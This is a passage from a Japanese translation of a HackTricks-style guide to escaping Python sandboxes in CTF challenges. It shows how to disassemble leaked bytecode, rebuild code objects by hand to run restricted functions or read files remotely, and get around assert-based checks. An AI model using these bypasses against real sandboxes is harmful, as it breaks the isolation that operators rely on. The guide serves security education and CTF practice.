**Pythonサンドボックスで`dis`をインポートできない場合**は、関数の**バイトコード**（`get_flag.func_code.co_code`）を取得して、ローカル環境で**逆アセンブル**できます。読み込まれる変数の内容（`LOAD_CONST`）は表示されませんが、`get_flag.func_code.co_consts`から推測できます。`LOAD_CONST`には読み込まれる変数のオフセットも示されているためです。

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>Pythonのコンパイル

ここで、実行できない関数について**何らかの方法で情報をダンプできる**ものの、それを**実行する** **必要がある**状況を想像してみましょう。\
次の例のように、その関数の**コードオブジェクトにアクセスできます**が、逆アセンブル結果を読むだけでは、**フラグの計算方法がわかりません**（_より複雑な`calc_flag`関数を想像してください_）。<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>コードオブジェクトの作成

まず、**コードオブジェクトを作成して実行する方法**を知る必要があります。そうすれば、漏えいした関数を実行するコードオブジェクトを作成できます:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Pythonのバージョンによって、`code_type`の**パラメーター**は**順序が異なる**場合があります。使用中のPythonバージョンでパラメーターの順序を確認するには、次のコマンドを実行するのが最善です:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>漏えいした関数の再作成

> [!WARNING]
> 次の例では、関数のコードオブジェクトから、関数を再作成するために必要なデータをすべて直接取得します。**実際の例**では、関数を実行するために必要な**値**は、**漏えいさせる必要がある** **`code_type`** です。

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>防御の回避

この記事の冒頭にある前の例では、**`compile`関数を使って任意のPythonコードを実行する方法**が分かります。これは、ループなども含む**スクリプト全体を** **1行で**実行できるため興味深いです（**`exec`** を使っても同じことができます）。\
いずれにせよ、ローカルマシン上で**作成**した**コンパイル済みオブジェクト**を**CTFマシン**で実行すると便利な場合があります（たとえば、CTF環境に`compiled`関数がない場合など）。

たとえば、_./poc.py_ を読み込む関数を手動でコンパイルして実行してみましょう。

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

`eval`または`exec`にアクセスできない場合は、**適切な関数**を作成できますが、直接呼び出すと通常、次のエラーが発生します: _制限モードではコンストラクターにアクセスできません_。そのため、この関数を呼び出すには、**制限された環境の外部にある関数が必要です。**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>コンパイル済みPythonコードの逆コンパイル

[**https://www.decompiler.com/**](https://www.decompiler.com)などのツールを使えば、コンパイル済みのPythonコードを**逆コンパイル**できます。

**こちらのチュートリアルをご覧ください**]：


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>Pythonいろいろ

### <span class="translation-source-anchor" id="assert"></span>アサート

`-O`パラメーターを指定して最適化付きで実行すると、Pythonはアサート文と**debug**の値に依存するコードを削除します。\
したがって、次のようなチェックは<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

回避されます

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Pythonサンドボックスの脱出 - CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Pythonサンドボックスからの脱出（NdH 2013予選の write-up）](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Python「サンドボックス」からの脱出](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [evalは本当に危険](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [アサーションがハッキングにつながる仕組み](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733（ReportLab rl_safe_eval式評価によるRCE）– NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoCと解説](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – xhtml2pdf/ReportLab CVE-2023-33733を悪用したRCEの獲得](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – Mirth ConnectのXStream RCE、Mirthのハッシュ解読、Flaskのf-string evalによる権限昇格](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 予選：作成者による解説（英語）](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [LLMのRCEの解剖 - CyberArk Threat Research Blog](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024 作成者による解説](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Pythonのstr.format()における脆弱性](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022 ツリーボックス](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - 雑記 - Pickle](https://checkoway.net/musings/pickle)
- [17] [AWS MCP Pythonサンドボックスを突破する](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - 構造的パターンマッチング：仕様](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Pythonドキュメント - 組み込み関数：`eval()` と `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
